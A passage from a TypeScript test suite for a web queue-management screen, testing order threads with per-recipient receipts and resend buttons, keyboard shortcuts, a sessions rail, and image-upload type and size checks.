    const ORDERS = vm.runInContext("ORDERS_Q", screen) as { PAGE: number; MAX: number };
    const limit = (value: number) => ownerOrdersQuerySchema.safeParse({ limit: String(value) }).success;
    assert.deepEqual([ownerOrdersQuerySchema.parse({}).limit, limit(ORDERS.MAX), limit(ORDERS.MAX + 1)], [ORDERS.PAGE, true, false]);
  });

  test("no tick reads the orders to every session", async () => {
    const urls: string[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, { URLSearchParams, window: { UI: uiStub() }, fetch: async (url: string) => { urls.push(url); return { status: 200, json: async () => ({ items: [], nextCursor: null }) }; } })) as ScreenModule;
    await (module.getThreadQ as (deps: unknown) => Promise<void>)({ ids: [], before: null, setThread: () => undefined });
    assert.deepEqual(Object.fromEntries(new URL(urls[0] as string, "http://monitor").searchParams), { limit: "30" });
  });

  test("the thread folds the copies of one send into one entry, the oldest order first", () => {
    const items = [
      copy({ id: 91, sendId: "s2", session: named("meadow", OTHER_ID) }), copy({ id: 90, sendId: "s2" }),
      buildItem({ id: 50, kind: "report", status: "delivered", options: [], answeredAt: "2026-11-11T09:00:00.000Z", answer: { code: null, text: "ship it" } }),
      copy({ id: 31, sendId: null, answeredAt: "2026-11-10T01:00:00.000Z", body: "old", session: named("meadow", OTHER_ID) }), copy({ id: 30, sendId: null, answeredAt: "2026-11-10T01:00:00.000Z", body: "old" }),
    ];
    const entries = call<Array<{ id: number; copies: Array<{ id: number }> }>>("getThreadEntriesQ", items);
    assert.deepEqual(entries.map((entry) => [entry.id, entry.copies.map((one) => one.id)]), [[30, [30, 31]], [50, [50]], [90, [90, 91]]]);
  });

  test("an order shows its text, a reply to a report leads its time line with Re: and the report's title", () => {
    // the bubble's text rides ProseText's prop → read beside the rendered text
    const text = (item: unknown) => {
      const tree = render("OrderEntryQ", { entry: call<unknown[]>("getThreadEntriesQ", [item])[0], onResend: () => undefined });
      return [collectText(tree), ...findNodes(tree, (node) => node.props?.atom === "ProseText").map((node) => String(node.props.text))].join(" ");
    };
    const message = text(copy({ id: 90, sendId: "s2", body: "rebase on main" }));
    const reply = text(buildItem({ id: 50, kind: "report", title: "Nightly sweep done", status: "delivered", options: [], answeredAt: "2026-11-11T09:00:00.000Z", answer: { code: null, text: "ship it" } }));
    assert.ok(message.includes("rebase on main") && !message.includes("Re:"), message);
    assert.ok(reply.includes("ship it") && reply.includes("Re: Nightly sweep done"), reply);
  });

  test("each recipient shows its one receipt word, and only a recipient that did not receive it can be resent", () => {
    const resent: unknown[] = [];
    const entry = call<unknown[]>("getThreadEntriesQ", [
      copy({ id: 90, sendId: "s2", status: "delivered", deliveredAt: "2026-11-12T12:28:00.000Z", session: named("harbor") }),
      copy({ id: 91, sendId: "s2", session: named("meadow", OTHER_ID) }),
      copy({ id: 92, sendId: "s2", status: "unacked", canResend: true, session: named("atrium", ENDED_ID) }),
      copy({ id: 93, sendId: "s2", session: buildSession({ id: REPLACED_ID, name: "quartz", state: "live", isWaiting: false }) }),
    ])[0];
    const tree = render("OrderEntryQ", { entry, onResend: (copies: Array<{ id: number }>) => resent.push(copies.map((one) => one.id)) });
    const rows = findNodes(tree, (node) => node.props?.className === "queue-recipient").map((node) => collectText(node));
    assert.deepEqual(
      rows.map((row) => [["harbor", "meadow", "atrium", "quartz"].find((name) => row.startsWith(name)), ["Received", "Not yet", "Not received", "Next turn"].find((word) => row.includes(word))]),
      [["harbor", "Received"], ["meadow", "Not yet"], ["atrium", "Not received"], ["quartz", "Next turn"]],
    );
    const resends = buttonLabelled(tree, "Resend");
    assert.equal(resends.length, 1);
    (resends[0]?.props.onClick as () => void)();
    assert.deepEqual(getPlain(resent), [[92]]);
  });

  // the page's busy state (queue.busy) names the copy a resend is for → only that recipient's row shows it
  const resendStates = [
    {
      name: "in flight → the pressed recipient's Resend and Resend to 2 read Resending… and take no press; the other row's stays",
      busy: new Map([[92, { isBusy: true, error: null }]]),
      rows: [["queue-recipient", [["Resend", false, true]], ""], ["queue-recipient", [["Resending…", true, false]], ""]],
      all: [["Resending…", true, false]],
    },
    {
      name: "refused → the reason under that recipient only, every Resend back at rest",
      busy: getRefusedBusy(92, "Refused: atrium ended."),
      rows: [["queue-recipient", [["Resend", false, true]], ""], ["queue-recipient", [["Resend", false, true]], ""], ["queue-recipient-refusal", [], "✕ Refused: atrium ended."]],
      all: [["Resend to 2", false, true]],
    },
  ];
  for (const row of resendStates) {
    test(`a recipient's resend: ${row.name}`, () => {
      const thread = { status: "ready", nextCursor: null, error: null, items: [
        copy({ id: 91, sendId: "s3", status: "unacked", canResend: true, session: named("meadow", OTHER_ID) }),
        copy({ id: 92, sendId: "s3", status: "unacked", canResend: true, session: named("atrium", ENDED_ID) }),
      ] };
      const { queue } = buildQueue({ busy: row.busy, orders: buildOrders({ thread }) });
      const tree = renderCard("OrdersViewQ", { queue: withList(queue, []) });
      const looks = (node: RenderedNode) => findNodes(node, (inner) => inner.type === "button").map((button) => [collectText(button).trim(), button.props["aria-busy"] === true, typeof button.props.onClick === "function"]);
      const [list] = findNodes(tree, (node) => node.props?.className === "queue-recipients");
      const items = findNodes(list as RenderedNode, (node) => node.type === "li").map((item) => [item.props.className, looks(item), findNodes(item, (inner) => inner.type === "p" && inner.props.role === "alert").map((line) => collectText(line).replace(/\s+/g, " ").trim()).join("")]);
      assert.deepEqual(items, row.rows);
      const inList = new Set(findNodes(list as RenderedNode, (node) => node.type === "button"));
      const all = findNodes(tree, (node) => node.type === "button" && !inList.has(node) && /^Resend/.test(collectText(node).trim()));
      assert.deepEqual(all.flatMap(looks), row.all);
    });
  }

  const lines = (count: number) => Array.from({ length: count }, (_, index) => `step ${index + 1}`).join("\n");
  const clamps = [
    { name: "12 lines show in full with no disclosure", body: lines(12), isClamped: false, more: [] },
    { name: "31 lines clamp at 12 under Show all 31 lines", body: lines(31), isClamped: true, more: ["Show all 31 lines"] },
  ];
  for (const row of clamps) {
    test(`an order's bubble: ${row.name}`, () => {
      const tree = render("OrderEntryQ", { entry: call<unknown[]>("getThreadEntriesQ", [copy({ id: 90, sendId: "s2", body: row.body })])[0], onResend: () => undefined });
      const [bubble] = findNodes(tree, (node) => String(node.props?.className ?? "").split(" ").includes("queue-bubble"));
      assert.equal(String(bubble?.props.className).split(" ").includes("is-clamped"), row.isClamped);
      assert.deepEqual(findNodes(tree, (node) => node.type === "summary").map((node) => collectText(node).trim()), row.more);
    });
  }

  const fan = (receipts: string[]) => receipts.map((receipt, index) => copy({
    id: 90 + index, sendId: "s7", session: named(`session-${index}`, randomUUID()),
    ...({
      received: { status: "delivered", deliveredAt: "2026-11-12T12:28:00.000Z" },
      notYet: {},
      notReceived: { status: "unacked", canResend: true },
      nextTurn: { session: buildSession({ id: randomUUID(), name: `session-${index}`, state: "live", isWaiting: false }) },
      missed: { ...buildMisses(1), session: buildSession({ id: randomUUID(), name: `session-${index}`, state: "live", isWaiting: true }) },
    } as Record<string, object>)[receipt],
  }));
  test("a roll-up counts the recipients that do not listen and those that missed it as their own segments and keeps them listed under its line", () => {
    const entry = call<unknown[]>("getThreadEntriesQ", fan(["received", "received", "received", "received", "notYet", "nextTurn", "missed"]))[0];
    const tree = render("OrderEntryQ", { entry, onResend: () => undefined });
    const [rollUp] = findNodes(tree, (node) => node.type === "summary");
    const [details] = findNodes(tree, (node) => node.type === "details");
    const outside = findNodes(tree, (node) => node.props?.className === "queue-recipient").filter((node) => !findNodes(details as RenderedNode, (inner) => inner === node).length);
    const line = collectText(rollUp as RenderedNode).replace(/\s+/g, " ");
    assert.deepEqual(
      [line.includes("7 sessions · 4 received · 1 not yet · 1 next turn · 1 missed"), outside.map((node) => collectText(node).split(/Next turn|Missed/)[0]?.trim())],
      [true, ["session-5", "session-6"]],
      line,
    );
  });
  test("five recipients or more fold into one roll-up line; a recipient that did not receive it stays listed under it", () => {
    const entry = call<unknown[]>("getThreadEntriesQ", fan(["received", "received", "received", "received", "received", "notYet", "notReceived"]))[0];
    const tree = render("OrderEntryQ", { entry, onResend: () => undefined });
    const [rollUp] = findNodes(tree, (node) => node.type === "summary");
    const line = collectText(rollUp as RenderedNode).replace(/\s+/g, " ");
    assert.ok(line.includes("7 sessions · 5 received · 1 not yet"), line);
    assert.ok(line.includes("1 not received"), line);
    const [details] = findNodes(tree, (node) => node.type === "details");
    const outside = findNodes(tree, (node) => node.props?.className === "queue-recipient").filter((node) => !findNodes(details as RenderedNode, (inner) => inner === node).length);
    assert.deepEqual(outside.map((node) => collectText(node).split(/Next turn|Not /)[0]?.trim()), ["session-6"]);
    assert.equal(findNodes(details as RenderedNode, (node) => node.props?.className === "queue-recipient").length, 6, "the not received one is listed once, outside");
  });

  test("four recipients keep a row each and no roll-up line", () => {
    const tree = render("OrderEntryQ", { entry: call<unknown[]>("getThreadEntriesQ", fan(["received", "notYet", "notYet", "notReceived"]))[0], onResend: () => undefined });
    assert.equal(findNodes(tree, (node) => node.type === "details").length, 0);
    assert.equal(findNodes(tree, (node) => node.props?.className === "queue-recipient").length, 4);
  });

  const resendAlls = [
    { name: "two that can be resent → Resend to 2, sent to those two only", receipts: ["received", "notReceived", "notYet", "notReceived"], label: ["Resend to 2"], ids: [91, 93] },
    { name: "one that can be resent → its own Resend only", receipts: ["received", "notReceived"], label: [], ids: [] },
  ];
  for (const row of resendAlls) {
    test(`resending several recipients: ${row.name}`, () => {
      const resent: unknown[] = [];
      const tree = render("OrderEntryQ", { entry: call<unknown[]>("getThreadEntriesQ", fan(row.receipts))[0], onResend: (copies: Array<{ id: number }>) => resent.push(getPlain(copies.map((one) => one.id))) });
      const all = findNodes(tree, (node) => node.type === "button" && /^Resend to /.test(collectText(node).trim()));
      assert.deepEqual(all.map((node) => collectText(node).trim()), row.label);
      if (all[0]) (all[0].props.onClick as () => void)();
      assert.deepEqual(resent, all[0] ? [row.ids] : []);
    });
  }

  // spec §9.2 → Label line: every receiving session by name, an ended, not reachable or next-turn one marked bare, its word spoken; none → said, all of it dim
  const labelLines = [
    { name: "the ticked names, an ended one tagged", ids: [SESSION_ID, ENDED_ID], text: "New order to nightly-docs-sweep, atrium-hooks", marks: ["Ended"] },
    { name: "no tick says so", ids: [], text: "New order · no session ticked", marks: [] },
    { name: "a ticked session that does not listen is marked, its word read with its name", ids: [OTHER_RAIL_ID, SESSION_ID], text: "New order to nightly-docs-sweep, meadow", marks: ["Next turn"], rows: [...SESSION_ROWS, buildSessionRow({ id: OTHER_RAIL_ID, name: "meadow", isWaiting: false })] },
    {
      name: "a marked name that is not last keeps its mark before the comma",
      ids: [ENDED_ID, OTHER_RAIL_ID, SESSION_ID],
      text: "New order to atrium-hooks, meadow, nightly-docs-sweep", marks: ["Ended", "Next turn"],
      rows: [SESSION_ROWS[1], buildSessionRow({ id: OTHER_RAIL_ID, name: "meadow", isWaiting: false }), SESSION_ROWS[0]],
    },
    {
      name: "a ticked session that is not reachable takes the rail's warn mark, not the pause mark",
      ids: [OTHER_RAIL_ID],
      text: "New order to meadow ⚠", marks: ["Not reachable"],
      rows: [...SESSION_ROWS, buildSessionRow({ id: OTHER_RAIL_ID, name: "meadow", state: "stale", isWaiting: false })],
    },
  ];
  for (const row of labelLines) {
    test(`the Orders composer's label line: ${row.name}`, () => {
      const region = row.rows ? { region: { status: "ready", data: { sessions: row.rows, hasMore: false }, error: null, busy: false } } : {};
      const tree = renderOrders({}, { selectedIds: row.ids, isEndedShown: true, ...region });
      const [label] = findNodes(tree, (node) => node.type === "label" && String(node.props.className).includes("field-label"));
      const marks = findNodes(label as RenderedNode, (node) => node.props?.role === "img").map((node) => node.props["aria-label"]);
      // collectText joins siblings with a space → a comma that follows its name in the DOM is joined back
      assert.deepEqual([collectText(label as RenderedNode).replace(/\s+/g, " ").replace(/ ,/g, ",").trim(), marks], [row.text, row.marks]);
    });
  }
});

// a focused element on the desk: `inside` = the selectors it sits within, `session` = the rail row it sits in
function buildKeyTarget({ tag = "DIV", type = "", inside = [] as string[], session = "" } = {}) {
  return {
    tagName: tag,
    type,
    isContentEditable: false,
    closest: (selector: string) => {
      if (selector === "[data-session]") return session ? { getAttribute: () => session } : null;
      return selector.split(",").some((part) => inside.includes(part.trim())) ? { querySelector: (inner: string) => keyRoot.querySelector(inner) } : null;
    },
  };
}

// document stand-in: each element the handlers reach records what was done to it
const keyActs: string[] = [];
const keyElement = (name: string) => ({ focus: () => keyActs.push(`focus ${name}`), click: () => keyActs.push(`click ${name}`) });
const keyRoot = {
  elements: {} as Record<string, unknown>,
  querySelector(selector: string) { return this.elements[selector] ?? null; },
  getElementById(id: string) { return this.elements[`#${id}`] ?? null; },
};

describe("desk keys", () => {
  const desk = buildKeyTarget();
  const sheet = buildKeyTarget({ inside: [".queue-sheet"] });
  // click or touch, a line break and send are the page's ways in → no single letter or digit is a key anywhere on the desk
  const singles = ["j", "k", "J", "r", "e", "l", "n", "o", "1", "3", "9", "0"];
  const places = [
    { name: "on the list", target: desk },
    { name: "in the sheet", target: sheet },
    { name: "on a radio in the sheet", target: buildKeyTarget({ tag: "INPUT", type: "radio", inside: [".queue-sheet"] }) },
    { name: "in Orders", target: buildKeyTarget({ inside: [".queue-orders"] }) },
  ];
  for (const place of places) {
    test(`a desk key: no single letter or digit is a key ${place.name}`, () => {
      const taken = singles.filter((key) => call("getDeskKeyQ", { key, metaKey: false, ctrlKey: false, altKey: false, defaultPrevented: false, target: place.target }) !== null);
      assert.deepEqual(taken, []);
    });
  }

  const rows = [
    { name: "Esc in the sheet goes back to the selected row", key: "Escape", target: sheet, expected: { name: "back" } },
    { name: "Esc in the sheet's field goes back too", key: "Escape", target: buildKeyTarget({ tag: "TEXTAREA", inside: [".queue-sheet"] }), expected: { name: "back" } },
    { name: "Esc on the list does nothing", key: "Escape", expected: null },
    { name: "Esc in Orders gives the focus back to the middle pane", key: "Escape", target: buildKeyTarget({ inside: [".queue-orders"] }), expected: { name: "leave" } },
    { name: "Esc in the Orders box gives it back too", key: "Escape", target: buildKeyTarget({ tag: "TEXTAREA", inside: [".queue-orders"] }), expected: { name: "leave" } },
    { name: "an open dialog takes the Esc first", key: "Escape", target: buildKeyTarget({ inside: ['[role="dialog"]', ".queue-orders"] }), expected: null },
    { name: "a key another handler took is left alone", key: "Escape", target: sheet, defaultPrevented: true, expected: null },
    { name: "Enter on a row goes into the sheet", key: "Enter", target: buildKeyTarget({ inside: ['[role="option"]'] }), expected: { name: "enter" } },
    { name: "Enter elsewhere is the control's own", key: "Enter", target: sheet, expected: null },
    { name: "Alt+Enter on a row is the browser's", key: "Enter", altKey: true, target: buildKeyTarget({ inside: ['[role="option"]'] }), expected: null },
    { name: "Cmd+Enter in the sheet presses its send", key: "Enter", metaKey: true, target: sheet, expected: { name: "send" } },
    { name: "Ctrl+Enter in Orders presses its send", key: "Enter", ctrlKey: true, target: buildKeyTarget({ inside: [".queue-orders"] }), expected: { name: "send" } },
    { name: "Cmd+Enter on the list does nothing", key: "Enter", metaKey: true, target: buildKeyTarget({ inside: ['[role="option"]'] }), expected: null },
  ];
  for (const row of rows) {
    test(`a desk key: ${row.name}`, () => {
      const event = { key: row.key, metaKey: row.metaKey ?? false, ctrlKey: row.ctrlKey ?? false, altKey: row.altKey ?? false, defaultPrevented: row.defaultPrevented ?? false, target: row.target ?? desk };
      assert.deepEqual(call("getDeskKeyQ", event), row.expected);
    });
  }

  const decision = buildItem({ id: 3 });
  const report = buildItem({ id: 5, kind: "report", options: [] });
  const order = buildItem({ id: 9, kind: "message", status: "answered", sendId: "s", options: [], session: buildSession({ id: ENDED_ID }) });
  // the desk with `selected` on the sheet (0 → the list, nothing open); `calls` records every queue act a key makes
  const deskWith = (selected: number, sessions: Record<string, unknown> = {}) => {
    const built = buildQueue({ sessions: buildSessions(sessions), openOrderRow: (row: { id: number }) => built.calls.push(["openOrderRow", row.id]) });
    const listed = withList(built.queue, [decision, report, order]);
    const groups = listed.groups as Array<{ rows: Array<{ id: number }> }>;
    const sheet = getSheet(groups, selected ? String(selected) : "");
    return { calls: built.calls, queue: { ...listed, sheet, selectedId: selected || null, steps: call("getStepsQ", groups, sheet.id, -1) } };
  };
  const press = (name: string, selected: number, extra: Record<string, unknown> = {}) => {
    keyActs.length = 0;
    const { calls, queue } = deskWith(selected, extra.sessions as Record<string, unknown>);
    (screen.putDeskKeyQ as (a: unknown, c: unknown) => void)({ name }, { queue, target: extra.target ?? desk, root: keyRoot });
    return { calls: getPlain(calls), acts: [...keyActs] };
  };

  const rowTarget = (id: number) => ({ ...buildKeyTarget({ inside: ['[role="option"]'] }), closest: (selector: string) => (selector === '[role="option"]' ? { id: `queue-row-${id}` } : null) });

  test("Enter on a row opens its sheet", () => assert.deepEqual(press("enter", 0, { target: rowTarget(5) }).calls, [["selectRow", 5]]));

  test("Enter on an order's row shows its entry in Orders and opens no sheet", () => assert.deepEqual(press("enter", 0, { target: rowTarget(9) }).calls, [["openOrderRow", 9]]));

  test("Esc from the sheet goes back to the list", () => assert.deepEqual(press("back", 5).calls, [["back"]]));

  test("Cmd+Enter presses the send-keyed button of the pane holding the focus, else its primary one", () => {
    keyRoot.elements = { '.queue-composer [data-key="send"], .queue-composer .btn.primary': keyElement("Send answer") };
    assert.deepEqual(press("send", 3, { target: sheet }).acts, ["click Send answer"]);
  });

  // spec §9.2 → Foot, §11: in Orders the send key answers as a press of the send button does, inked or not
  // → the rendered order composer, a key on its box bubbling to the desk as the page wires it
  const ordersKeyDesk = async (targets: { ids: string[]; names: string[]; endedCount: number }) => {
    const focused: string[] = [];
    const sent: unknown[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub(), document: { querySelector: (selector: string) => ({ focus: () => focused.push(selector) }), getElementById: (id: string) => ({ focus: () => focused.push(`#${id}`) }) } },
    })) as ScreenModule;
    const composer: Record<string, unknown> = { text: "rebase on main", isBusy: false, error: null };
    const orders = buildOrders({ composer, putError: (error: unknown) => { composer.error = error; }, send: (body: unknown) => sent.push(getPlain(body)) });
    const queue = withList(buildQueue({ orders }).queue, []);
    const draw = () => {
      const box = (module.getOrderBoxQ as (q: unknown) => unknown)(queue);
      const tray = (module.getTrayQ as (o: unknown) => unknown)({ fieldId: "queue-order-text", box });
      return renderScreen((module.React as typeof screen.React).createElement(module.OrderComposerQ as Component, { queue, targets, box, tray })) as RenderedNode;
    };
    const tree = draw();
    // the pane's querySelector, read off the rendered composer by each listed selector's last part (classes and one attribute), the first match winning
    const findBySelector = (selector: string) => {
      const last = selector.trim().split(/\s+/).pop() ?? "";
      const attr = /\[([\w-]+)="([^"]*)"\]/.exec(last);
      const classes = last.replace(/\[.*\]/, "").split(".").filter(Boolean);
      return findNodes(tree, (one) => {
        const names = String(one.props?.className ?? "").split(/\s+/);
        return (classes.length > 0 || attr !== null) && classes.every((name) => names.includes(name)) && (!attr || one.props?.[attr[1]] === attr[2]);
      })[0];
    };
    const pane = {
      querySelector: (selector: string) => {
        const node = selector.split(",").map(findBySelector).find(Boolean);
        return node ? { click: () => (node.props.onClick as (() => void) | undefined)?.(), focus: () => focused.push(selector) } : null;
      },
    };
    const inOrders = (tag: string) => ({ tagName: tag, type: "", isContentEditable: false, closest: (selector: string) => (selector.split(",").some((part) => part.trim() === ".queue-orders") ? pane : null) });
    // the key on `target`: the box's own handler first when the focus is in it, then the desk's unless the box took it
    const pressSend = (target: ReturnType<typeof inOrders>) => {
      const event = { key: "Enter", metaKey: true, ctrlKey: false, altKey: false, defaultPrevented: false, target, preventDefault() { this.defaultPrevented = true; } };
      if (target.tagName === "TEXTAREA") {
        const [field] = findNodes(tree, (one) => one.type === "textarea");
        (field?.props.onKeyDown as (e: unknown) => void)(event);
      }
      const action = (module.getDeskKeyQ as (e: unknown) => { name: string } | null)(event);
      if (action) (module.putDeskKeyQ as (a: unknown, c: unknown) => void)(action, { queue, target, root: pane });
    };
    return { focused, sent, composer, draw, pressSend, inOrders };
  };

  const untickedSends = [
    { name: "in the Orders box", tag: "TEXTAREA" },
    { name: "elsewhere in Orders", tag: "DIV" },
  ];
  for (const row of untickedSends) {
    test(`Cmd+Enter ${row.name} with nothing ticked sends nothing, says the tick is missing and focuses the rail, as the button does`, async () => {
      const desk = await ordersKeyDesk({ ids: [], names: [], endedCount: 0 });
      desk.pressSend(desk.inOrders(row.tag));
      assert.deepEqual([desk.sent, desk.composer.error, desk.focused], [[], "Tick at least one session in the rail.", [".queue-sessions .ctl-checkbox"]]);
      assert.equal(collectText(desk.draw()).includes("Tick at least one session in the rail."), true);
    });
  }

  test("Cmd+Enter in the Orders box with a session ticked sends the order once", async () => {
    const desk = await ordersKeyDesk({ ids: [SESSION_ID], names: ["atrium"], endedCount: 0 });
    desk.pressSend(desk.inOrders("TEXTAREA"));
    assert.deepEqual([desk.sent, desk.composer.error], [[{ sessionIds: [SESSION_ID], text: "rebase on main" }], null]);
  });

  const named = [
    { name: "a report's Mark as read and Read later", item: report, labels: ["Mark as read", "Read later"] },
    { name: "a decision's Answer later", item: decision, labels: ["Answer later"] },
  ];
  for (const row of named) {
    test(`the sheet's buttons carry no letter key: ${row.name}`, () => {
      const tree = renderSheet({ item: row.item, queue: buildQueue().queue });
      for (const label of row.labels) {
        const [button] = buttonLabelled(tree, label);
        assert.equal(button?.props["data-key"], undefined, label);
        assert.doesNotMatch(String(button?.props.title ?? ""), /\(\w\)$/, label);
      }
    });
  }

  test("a key pressed on the desk reaches the queue: Esc in the sheet goes back, a letter does nothing", () => {
    const { calls, queue } = deskWith(3);
    const tree = render("QueueDeskQ", { queue });
    const [root] = findNodes(tree, (node) => typeof node.props?.className === "string" && node.props.className.startsWith("queue-desk"));
    const press = (key: string) => (root?.props.onKeyDown as (e: unknown) => void)({ key, metaKey: false, ctrlKey: false, altKey: false, defaultPrevented: false, target: sheet, preventDefault: () => undefined });
    press("n");
    press("Escape");
    assert.deepEqual(getPlain(calls), [["back"]]);
  });

  // spec §9.2 → Esc in the pane gives the focus back to the middle pane: the sheet's body, or the list's current row
  const leaves = [
    { name: "with a sheet open, to its body", selected: 5, elements: { ".queue-sheet > .card-body": "sheet body", "#queue-row-5": "row 5" }, expected: ["focus sheet body"] },
    { name: "on the list, to the current row", selected: 0, current: 3, elements: { "#queue-row-3": "row 3" }, expected: ["focus row 3"] },
    { name: "on the list with no current row, to its tab stop", selected: 0, elements: { '.queue-listbox [tabindex="0"]': "first row" }, expected: ["focus first row"] },
  ];
  for (const row of leaves) {
    test(`Esc in Orders gives the focus back to the middle pane: ${row.name}`, () => {
      keyActs.length = 0;
      keyRoot.elements = Object.fromEntries(Object.entries(row.elements).map(([selector, name]) => [selector, keyElement(name)]));
      const { queue } = deskWith(row.selected);
      (screen.putDeskKeyQ as (a: unknown, c: unknown) => void)({ name: "leave" }, { queue: { ...queue, selectedId: row.selected || (row.current ?? null) }, target: desk, root: keyRoot });
      assert.deepEqual([...keyActs], row.expected);
    });
  }

  test("the list head's card has no info control", () => {
    const tree = render("QueueListQ", { queue: withList(buildQueue().queue, [decision]) });
    const [card] = findNodes(tree, (node) => node.props?.atom === "Card");
    assert.deepEqual([card?.props.info, card?.props.infoLabel], [undefined, undefined]);
  });
});

describe("sessions region", () => {
  test("the list read follows the Account filter, drops ticks on rows no longer listed or selectable, and says the dropped one", async () => {
    const urls: string[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      URLSearchParams,
      window: { UI: realUi },
      fetch: async (url: string) => {
        urls.push(url);
        return { status: 200, json: async () => ({ sessions: SESSION_ROWS, hasMore: false }) };
      },
    })) as ScreenModule;
    let region: unknown = realUi.INITIAL_REGION_STATE;
    let selectedIds = ["9b2e7c41-0d3a-4c55-8e1f-2a6b9c4d7e10", SESSION_ID, REPLACED_ID];
    const lines: string[] = [];
    await (module.getSessionsQ as (deps: unknown) => Promise<void>)({
      profile: "work dev",
      setRegion: (next: (prev: unknown) => unknown) => { region = next(region); },
      getIds: () => selectedIds,
      setSelectedIds: (next: (prev: string[]) => string[]) => { selectedIds = next(selectedIds); },
      onDropped: (line: string) => lines.push(line),
    });
    assert.deepEqual(urls, ["/api/queue/owner/sessions?profile=work+dev"]);
    assert.equal((getPlain(region) as { data: { sessions: unknown[] } }).data.sessions.length, 3);
    assert.deepEqual(getPlain(selectedIds), [SESSION_ID]);
    assert.deepEqual(lines, ["⚠ nightly-docs-sweep no longer takes orders and was unticked."]);
  });

  const views = [
    { name: "a failed read shows the shared region failure with Retry", region: { status: "error", data: null, error: "HTTP 503 database_unavailable", busy: false }, atom: "RegionUnavailable" },
    { name: "no session at all shows the empty state", region: { status: "ready", data: { sessions: [], hasMore: false }, error: null, busy: false }, atom: "EmptyState" },
    { name: "a loaded list shows the session rows", region: buildSessions().region, atom: "row" },
  ];
  for (const view of views) {
    test(view.name, () => {
      const { tree } = renderRail({ region: view.region });
      assert.equal(findNodes(tree, (node) => node.props?.atom === view.atom || (view.atom === "row" && node.props?.["data-session"] === SESSION_ID)).length, 1);
    });
  }

  test("the desk reads Sessions, then the middle pane, then Orders", () => {
    const tree = render("QueueDeskQ", { queue: withList(buildQueue().queue, [buildItem({ id: 1 })]) });
    const order = findNodes(tree, (node) => ["SessionsRegionQ", "QueueListQ", "QueueSheetQ", "OrdersViewQ"].includes(node.type)).map((node) => node.type);
    assert.deepEqual(order, ["SessionsRegionQ", "QueueListQ", "QueueSheetQ", "OrdersViewQ"]);
  });

  test("an empty rail says no session is connected, over one sentence on what fills it", () => {
    const { tree } = renderRail({ region: { status: "ready", data: { sessions: [], hasMore: false }, error: null, busy: false } });
    const [empty] = findNodes(tree, (node) => node.props?.atom === "EmptyState");
    assert.deepEqual({ message: empty?.props.message, hint: empty?.props.hint }, { message: "No connected sessions", hint: "A session appears here while it is connected." });
  });

  test("the Sessions head holds no New order", () => assert.equal(buttonLabelled(renderRail().tree, "New order").length, 0));
});

test("a row's age carries no verb", () => {
  const rows = call<Array<{ rows: unknown[] }>>("getGroupsQ", [buildItem({ id: 1 }), buildItem({ id: 2, kind: "message", status: "delivered", sendId: "s" })]).flatMap((group) => group.rows);
  for (const row of rows) {
    const text = collectText(render("QueueRowQ", { row, isSelected: false, cols: ["tag", "fact"], view: { isNameShown: true, isAccountShown: false }, onSelect: () => undefined }));
    assert.doesNotMatch(text, /\b(asked|sent)\b/, text);
  }
});

// Real 3 × 2 files, the same bytes the upload route's own tests store; WebP is a real 1 × 1 lossless file
const SAMPLE_IMAGE = {
  png: Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAMAAAACCAIAAAASFvFNAAAAEElEQVR4nGP4z8AAQQxwFgBB0gX7h/C5SAAAAABJRU5ErkJggg==", "base64"),
  gif: Buffer.from("R0lGODdhAwACAJEAAAAAAP8AAP///wAAACH5BAQAAAAALAAAAAADAAIAAAICjF8AOw==", "base64"),
  webp: Buffer.from("UklGRhoAAABXRUJQVlA4TA0AAAAvAAAAEAcQERGIiP4HAA==", "base64"),
  jpeg: Buffer.from("/9j/4AAQSkZJRgABAQAASABIAAD/wAARCAACAAMDASIAAhEBAxEB/9oADAMBAAIRAxEAPwD4vooor+Uz/fw//9k=", "base64"),
} as const;
const IMAGE_ID = ["0b6f3c1e-7a2d-4e8b-9c5f-1d2e3f4a5b6c", "1c7a4d2f-8b3e-4f9c-8d6a-2e3f4a5b6c7d", "2d8b5e3a-9c4f-4a0d-9e7b-3f4a5b6c7d8e"];
const shot = (index: number, fields: Record<string, unknown> = {}) => ({ key: `s${index}`, name: `shot-${index + 1}.png`, bytes: 1258291, status: "stored", id: IMAGE_ID[index], src: `/api/queue/owner/images/${IMAGE_ID[index]}`, ...fields });

describe("images in a composer", () => {
  const IMAGES = vm.runInContext("IMAGES_Q", screen) as { MAX: number; BYTES_MAX: number; NAME_MAX: number };

  // the page checks a file before it uploads it → it may refuse less than the server, never more
  const sniffs = [
    ...Object.entries(SAMPLE_IMAGE).map(([type, bytes]) => ({ name: `a real ${type}`, bytes })),
    { name: "a PDF renamed .png", bytes: Buffer.from("%PDF-1.7\n1 0 obj << >> endobj\n") },
    { name: "an SVG", bytes: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"></svg>') },
    { name: "an empty file", bytes: Buffer.alloc(0) },
  ];
  for (const row of sniffs) {
    test(`the page reads the type from the bytes as the server does: ${row.name}`, () => {
      assert.equal(call("getImageTypeQ", new Uint8Array(row.bytes)), getImageFacts(row.bytes)?.type ?? null);
    });
  }

  test("the page's limits are the server's: 8 ids pass a reply and 9 do not, 10 MB is the upload cap, a long or two-line name still passes", () => {
    const ids = (count: number) => Array.from({ length: count }, () => randomUUID());
    assert.equal(replyBodySchema.safeParse({ text: "see the shots", attachmentIds: ids(IMAGES.MAX) }).success, true);
    assert.equal(replyBodySchema.safeParse({ text: "see the shots", attachmentIds: ids(IMAGES.MAX + 1) }).success, false);
    assert.equal(IMAGES.BYTES_MAX, IMAGE_BYTES_MAX);
    for (const name of [`${"화면".repeat(200)}.png`, "line one\nline two.png", "\t"]) {
      assert.equal(imageUploadQuerySchema.safeParse({ name: call("getUploadNameQ", name) }).success, true, JSON.stringify(name));
    }
  });

  const file = (name: string, type: string | null, bytes = 1258291) => ({ name, type, bytes });
  // spec §9.8 → Limits: the files that pass are still added; one line says what was not
  const plans = [
    { name: "three images to an empty box are all added", count: 0, files: [file("a.png", "png"), file("b.jpg", "jpeg"), file("c.webp", "webp")], added: ["a.png", "b.jpg", "c.webp"], line: null },
    { name: "past eight the rest are counted", count: 6, files: [file("a.png", "png"), file("b.png", "png"), file("c.png", "png"), file("d.png", "png")], added: ["a.png", "b.png"], line: "Up to 8 images per order: 2 were not added." },
    { name: "a PDF is named", count: 0, files: [file("plan.pdf", null), file("a.png", "png")], added: ["a.png"], line: "plan.pdf was not added: only PNG, JPEG, WebP or GIF images." },
